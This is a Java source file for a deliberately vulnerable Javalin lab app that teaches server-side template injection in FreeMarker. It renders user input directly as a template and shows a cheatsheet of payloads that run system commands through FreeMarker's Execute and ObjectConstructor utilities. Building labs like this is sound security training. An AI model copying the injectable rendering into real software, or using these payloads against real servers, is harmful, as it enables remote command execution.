package lab;

import freemarker.template.Configuration;
import freemarker.template.Template;
import io.javalin.Javalin;

import java.io.StringReader;
import java.io.StringWriter;
import java.util.HashMap;

public class App {
    static final String TITLE = "SSTI Lab — FreeMarker (Java / Javalin)";
    static final String PROBE = "${7*7}";
    static final String CHEATSHEET =
        "Probe:    ${7*7}  -> 49\n" +
        "Execute:  <#assign ex=\"freemarker.template.utility.Execute\"?new()>${ex(\"id\")}\n" +
        "Ctor:     <#assign c=\"freemarker.template.utility.ObjectConstructor\"?new()>" +
                  "${c(\"java.lang.ProcessBuilder\",\"id\").start()}\n" +
        "Dump:     ${.data_model}";

    public static void main(String[] args) throws Exception {
        Configuration cfg = new Configuration(Configuration.VERSION_2_3_33);
        var app = Javalin.create().start(8080);

        app.get("/", ctx -> ctx.html(page(PROBE, "")));
        app.post("/", ctx -> {
            String payload = ctx.formParam("payload");
            if (payload == null) payload = "";
            String block;
            try {
                Template t = new Template("ssti", new StringReader(payload), cfg);
                StringWriter out = new StringWriter();
                t.process(new HashMap<>(), out);
                block = "<h2>Result</h2><pre>" + esc(out.toString()) + "</pre>";
            } catch (Exception e) {
                block = "<h2>Error</h2><pre>" + esc(e.getMessage()) + "</pre>";
            }
            ctx.html(page(payload, block));
        });
    }

    static String page(String payload, String resultBlock) {
        return String.format("""
<!DOCTYPE html>
<html><head><title>%s</title></head><body>
<h1>%s</h1>
<form method="POST" action="/">
  <textarea name="payload" rows="6" cols="80">%s</textarea><br><br>
  <input type="submit" value="Render">
</form>
%s
<hr><h2>Cheatsheet</h2><pre>%s</pre>
</body></html>""", TITLE, TITLE, esc(payload), resultBlock, esc(CHEATSHEET));
    }

    static String esc(String s) {
        if (s == null) return "";
        return s.replace("&", "&amp;").replace("<", "&lt;")
                .replace(">", "&gt;").replace("\"", "&quot;");
    }
}
